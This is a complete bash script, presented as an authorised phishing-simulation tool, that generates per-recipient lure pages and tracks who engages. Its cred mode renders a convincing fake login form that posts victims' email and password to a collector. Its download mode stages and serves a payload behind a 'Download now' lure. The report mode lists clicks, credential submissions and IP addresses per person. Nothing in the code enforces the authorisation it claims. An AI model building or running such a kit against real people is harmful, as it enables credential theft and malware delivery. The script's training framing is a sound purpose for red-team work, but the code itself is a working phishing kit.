#!/usr/bin/env bash
#
# phishlink.sh - authorised phishing-simulation link builder
#
# Generates one unique, tokenised link per recipient so that clicks and
# credential submissions can be attributed during an approved exercise.
#
# Modes
#   cred      login-form lure, submits to the collector (/c)
#   redirect  lure that forwards the visitor to --target-url
#   download  lure linking straight to a payload served by the collector
#   qr        redirect mode, plus a terminal QR code per link
#
# Quick start
#   ./phishlink.sh init   --campaign ./camp --secret "$(openssl rand -hex 16)"
#   ./phishlink.sh gen    --campaign ./camp --users users.txt --mode cred \
#                         --base-url http://127.0.0.1:8080
#   ./phishlink.sh serve  --campaign ./camp --port 8080
#   ./phishlink.sh report --campaign ./camp
#
set -euo pipefail

VERSION="1.0"
SCRIPT_DIR="$(cd -- "$(dirname -- "${BASH_SOURCE[0]}")" && pwd)"

die()  { printf '[!] %s\n' "$*" >&2; exit 2; }
info() { printf '[*] %s\n' "$*"; }
ok()   { printf '[+] %s\n' "$*"; }
need() { command -v "$1" >/dev/null 2>&1 || die "missing dependency: $1"; }

usage() {
cat <<'EOF'
phishlink.sh - authorised phishing-simulation link builder

  init    --campaign DIR --secret STR
  gen     --campaign DIR --users FILE --mode MODE --base-url URL [options]
  serve   --campaign DIR [--port 8080]
  report  --campaign DIR
  list    --campaign DIR

gen modes
  cred | redirect | download | qr

gen options
  --base-url URL     base URL of the lure/collector host (required)
  --target-url URL   forwarding destination for redirect/qr modes
  --payload FILE     file to deliver for download mode (staged into the kit)
  --lure-title TXT   headline shown on the lure page
  --display-name F   fallback display name for recipients without one

users file format (one per line, blank lines and #comments ignored)
  alice@example.com
  bob@example.com,Bob Smith
EOF
}

# ---------- helpers ----------------------------------------------------------

resolve_campaign() {
  local d="$1"
  [[ -n "$d" ]] || die "--campaign is required"
  [[ -d "$d" ]] || die "campaign directory not found: $d"
  (cd -- "$d" && pwd)
}

require_initialised() {
  local c="$1"
  [[ -f "$c/campaign.json" ]] || die "not a campaign dir (run: init --campaign $c --secret ...)"
}

token_for() { printf '%s|%s|%s' "$1" "$2" "$3" | sha256sum | cut -c1-16; }

html_escape() {
  sed -e 's/&/\&amp;/g' -e 's/</\&lt;/g' -e 's/>/\&gt;/g' \
      -e 's/"/\&quot;/g' -e "s/'/\&#39;/g"
}

# ---------- init -------------------------------------------------------------

cmd_init() {
  local campaign="" secret=""
  while [[ $# -gt 0 ]]; do
    case "$1" in
      --campaign) campaign="$2"; shift 2 ;;
      --secret)   secret="$2";   shift 2 ;;
      -h|--help)  usage; exit 0 ;;
      *) die "unknown option for init: $1" ;;
    esac
  done
  [[ -n "$campaign" ]] || die "--campaign is required"
  [[ -n "$secret"   ]] || die "--secret is required (use: openssl rand -hex 16)"

  mkdir -p -- "$campaign"/{lures,logs,payload}
  if [[ -f "$campaign/campaign.json" ]]; then
    info "campaign already initialised: $campaign"
  else
    cat > "$campaign/campaign.json" <<JSON
{
  "version": "$VERSION",
  "created": "$(date -u +%Y-%m-%dT%H:%M:%SZ)",
  "secret_sha256": "$(printf '%s' "$secret" | sha256sum | cut -d' ' -f1)"
}
JSON
    printf 'user,token,url,mode,created_utc\n' > "$campaign/links.csv"
    ok "initialised campaign: $campaign"
  fi

  local sf="${PHISHLINK_SECRET_FILE:-$HOME/.phishlink_rt01.secret}"
  ( umask 077; printf '%s\n' "$secret" > "$sf" )
  ok "secret stored 0600 at $sf (override with PHISHLINK_SECRET_FILE)"
}

# ---------- lure rendering ---------------------------------------------------
# render_lure <token> <user> <link> <mode> <target> <collector_base> <out> <title> <display>
render_lure() {
  local token="$1" user="$2" link="$3" mode="$4" target="$5" base="$6" \
        out="$7" title="$8" display="$9"
  local user_e title_e display_e target_e link_e tok_e
  user_e="$(printf '%s' "$user" | html_escape)"
  title_e="$(printf '%s' "$title" | html_escape)"
  display_e="$(printf '%s' "$display" | html_escape)"
  target_e="$(printf '%s' "$target" | html_escape)"
  link_e="$(printf '%s' "$link" | html_escape)"
  tok_e="$(printf '%s' "$token" | html_escape)"

  local body
  case "$mode" in
    cred)
      body=$(cat <<HTML
    <h2>${title_e}</h2>
    <p class="sub">Signed in as <strong>${user_e}</strong> &middot; session verified</p>
    <form method="POST" action="${base}/c">
      <input type="hidden" name="token" value="${tok_e}">
      <input type="hidden" name="user"  value="${user_e}">
      <label>Email<input name="email" type="text" value="${user_e}" autocomplete="username"></label>
      <label>Password<input name="password" type="password" autocomplete="current-password" autofocus></label>
      <button type="submit">Continue</button>
    </form>
HTML
)
      ;;
    redirect|qr)
      body=$(cat <<HTML
    <h2>${title_e}</h2>
    <p class="sub">Hi <strong>${display_e}</strong>, your document is ready.</p>
    <p><a class="btn" href="${target_e}">Open document</a></p>
    <p class="tiny">If nothing happens, use the button above.</p>
HTML
)
      ;;
    download)
      body=$(cat <<HTML
    <h2>${title_e}</h2>
    <p class="sub">Hi <strong>${display_e}</strong>, the file you requested is ready.</p>
    <p><a class="btn" href="${link_e}">Download now</a></p>
    <p class="tiny">Link expires in 48 hours.</p>
HTML
)
      ;;
    *) die "unsupported mode: $mode" ;;
  esac

  cat > "$out" <<HTML
<!DOCTYPE html>
<html lang="en"><head><meta charset="utf-8">
<meta name="viewport" content="width=device-width,initial-scale=1">
<meta name="referrer" content="no-referrer">
<title>${title_e}</title>
<style>
 :root{color-scheme:light}
 *{box-sizing:border-box}
 body{margin:0;min-height:100vh;display:grid;place-items:center;background:#f2f4f8;
      font:16px/1.5 -apple-system,Segoe UI,Roboto,Helvetica,Arial,sans-serif;color:#1c2430}
 .card{width:min(420px,92vw);background:#fff;border:1px solid #dde3ec;border-radius:14px;
       padding:28px 26px;box-shadow:0 10px 30px rgba(20,30,50,.08)}
 h2{margin:0 0 6px;font-size:20px}
 .sub{margin:0 0 18px;color:#5b6b80;font-size:14px}
 label{display:block;margin:0 0 12px;font-size:13px;color:#43516a}
 input{width:100%;margin-top:6px;padding:11px 12px;border:1px solid #c9d3e2;border-radius:9px;font-size:15px}
 button,.btn{display:block;width:100%;margin-top:8px;padding:12px;border:0;border-radius:9px;
       background:#2563eb;color:#fff;font-size:15px;font-weight:600;text-align:center;
       text-decoration:none;cursor:pointer}
 button:hover,.btn:hover{background:#1d4ed8}
 .tiny{margin-top:14px;color:#8090a6;font-size:12px}
</style></head>
<body><main class="card">
${body}
</main></body></html>
HTML
}

# ---------- gen --------------------------------------------------------------

cmd_gen() {
  local campaign="" users="" mode="" base_url="" target_url="" payload="" \
        title="Document shared with you" display=""
  while [[ $# -gt 0 ]]; do
    case "$1" in
      --campaign)     campaign="$2"; shift 2 ;;
      --users)        users="$2"; shift 2 ;;
      --mode)         mode="$2"; shift 2 ;;
      --base-url)     base_url="$2"; shift 2 ;;
      --target-url)   target_url="$2"; shift 2 ;;
      --payload)      payload="$2"; shift 2 ;;
      --lure-title)   title="$2"; shift 2 ;;
      --display-name) display="$2"; shift 2 ;;
      -h|--help)      usage; exit 0 ;;
      *) die "unknown option for gen: $1" ;;
    esac
  done

  [[ -n "$campaign" ]]  || die "--campaign is required"
  [[ -n "$users"     ]] || die "--users is required"
  [[ -n "$mode"      ]] || die "--mode is required (cred|redirect|download|qr)"
  [[ -n "$base_url"  ]] || die "--base-url is required, e.g. http://127.0.0.1:8080"
  base_url="${base_url%/}"
  [[ -f "$users" ]] || die "users file not found: $users"

  local camp; camp="$(resolve_campaign "$campaign")"
  require_initialised "$camp"

  local sf="${PHISHLINK_SECRET_FILE:-$HOME/.phishlink_rt01.secret}"
  [[ -f "$sf" ]] || die "secret file missing: $sf"
  local secret; secret="$(<"$sf")"

  case "$mode" in cred|redirect|download|qr) ;; *) die "bad --mode: $mode" ;; esac
  [[ "$mode" == redirect || "$mode" == qr ]] && [[ -z "$target_url" ]] \
    && die "--target-url is required for $mode mode"
  if [[ "$mode" == download ]]; then
    [[ -f "$payload" ]] || die "--payload FILE is required for download mode"
    cp -- "$payload" "$camp/payload/"
    info "payload staged: payload/$(basename -- "$payload")"
  fi

  local n=0 email name token link outfile
  while IFS= read -r line || [[ -n "$line" ]]; do
    line="${line%$'\r'}"
    [[ -z "${line//[[:space:]]/}" ]] && continue
    [[ "${line:0:1}" == "#" ]] && continue
    email="${line%%,*}"
    name="${line#*,}"
    [[ "$name" == "$email" ]] && name=""
    [[ -z "$name" && -n "$display" ]] && name="$display"
    [[ -z "$name" ]] && name="${email%%@*}"

    n=$((n+1))
    token="$(token_for "$email" "$secret" "$n")"

    if [[ "$mode" == download ]]; then
      link="$base_url/payload/$(basename -- "$payload")?t=$token"
    else
      link="$base_url/lures/$token.html"
    fi

    outfile="$camp/lures/$token.html"
    render_lure "$token" "$email" "$link" "$mode" "$target_url" \
                "$base_url" "$outfile" "$title" "$name"

    printf '%s,%s,%s,%s,%s\n' "$email" "$token" "$link" "$mode" \
      "$(date -u +%Y-%m-%dT%H:%M:%SZ)" >> "$camp/links.csv"

    if [[ "$mode" == qr ]] && command -v qrencode >/dev/null 2>&1; then
      printf '\n--- %s ---\n' "$email"
      qrencode -t ANSIUTF8 -- "$link"
    fi
  done < "$users"

  [[ "$n" -gt 0 ]] || die "no recipients parsed from $users"
  ok "generated $n unique $mode link(s)"
  info "index: $camp/links.csv"
  info "lures: $camp/lures/"
}

# ---------- serve ------------------------------------------------------------

cmd_serve() {
  local campaign="" port="8080"
  while [[ $# -gt 0 ]]; do
    case "$1" in
      --campaign) campaign="$2"; shift 2 ;;
      --port)     port="$2"; shift 2 ;;
      -h|--help)  usage; exit 0 ;;
      *) die "unknown option for serve: $1" ;;
    esac
  done
  local camp; camp="$(resolve_campaign "$campaign")"
  require_initialised "$camp"
  need python3

  local collector="$SCRIPT_DIR/collector.py"
  [[ -f "$collector" ]] || die "collector.py not found next to this script"
  info "serving campaign on 0.0.0.0:$port (Ctrl-C to stop)"
  exec python3 "$collector" --campaign "$camp" --port "$port"
}

# ---------- report -----------------------------------------------------------

cmd_report() {
  local campaign=""
  while [[ $# -gt 0 ]]; do
    case "$1" in
      --campaign) campaign="$2"; shift 2 ;;
      -h|--help)  usage; exit 0 ;;
      *) die "unknown option for report: $1" ;;
    esac
  done
  local camp; camp="$(resolve_campaign "$campaign")"
  require_initialised "$camp"

  local events="$camp/logs/events.jsonl"
  [[ -f "$events" ]] || { info "no events yet ($events)"; return 0; }

  python3 - "$camp" <<'PY'
import csv, json, os, sys
from collections import defaultdict

camp = sys.argv[1]
links = {}
with open(os.path.join(camp, "links.csv"), newline="") as fh:
    for row in csv.DictReader(fh):
        links[row["token"]] = row

clicks, submits, ips = defaultdict(int), defaultdict(int), defaultdict(set)
for line in open(os.path.join(camp, "logs", "events.jsonl")):
    line = line.strip()
    if not line:
        continue
    try:
        ev = json.loads(line)
    except json.JSONDecodeError:
        continue
    tok = ev.get("token") or ""
    ips[tok].add(ev.get("ip", "?"))
    if ev.get("event") == "submit":
        submits[tok] += 1
    elif ev.get("event") == "click":
        clicks[tok] += 1

print(f"{'recipient':34} {'token':18} {'clicks':>6} {'submits':>8}  ips")
print("-" * 88)
for tok, row in links.items():
    if clicks[tok] or submits[tok]:
        print(f"{row['user'][:34]:34} {tok:18} {clicks[tok]:>6} {submits[tok]:>8}  "
              f"{','.join(sorted(ips[tok]))}")

total = len(links)
hit = sum(1 for t in links if clicks[t] or submits[t])
print("-" * 88)
rate = 0 if not total else round(100 * hit / total, 1)
print(f"recipients={total}  engaged={hit}  click_rate={rate}%")
PY
}

# ---------- list -------------------------------------------------------------

cmd_list() {
  local campaign=""
  while [[ $# -gt 0 ]]; do
    case "$1" in
      --campaign) campaign="$2"; shift 2 ;;
      -h|--help)  usage; exit 0 ;;
      *) die "unknown option for list: $1" ;;
    esac
  done
  local camp; camp="$(resolve_campaign "$campaign")"
  require_initialised "$camp"
  column -s, -t < "$camp/links.csv" 2>/dev/null || cat "$camp/links.csv"
}

# ---------- dispatch ---------------------------------------------------------

main() {
  [[ $# -gt 0 ]] || { usage; exit 1; }
  local cmd="$1"; shift
  case "$cmd" in
    init)   cmd_init   "$@" ;;
    gen)    cmd_gen    "$@" ;;
    serve)  cmd_serve  "$@" ;;
    report) cmd_report "$@" ;;
    list)   cmd_list   "$@" ;;
    -h|--help|help) usage ;;
    *) die "unknown command: $cmd (try --help)" ;;
  esac
}

main "$@"
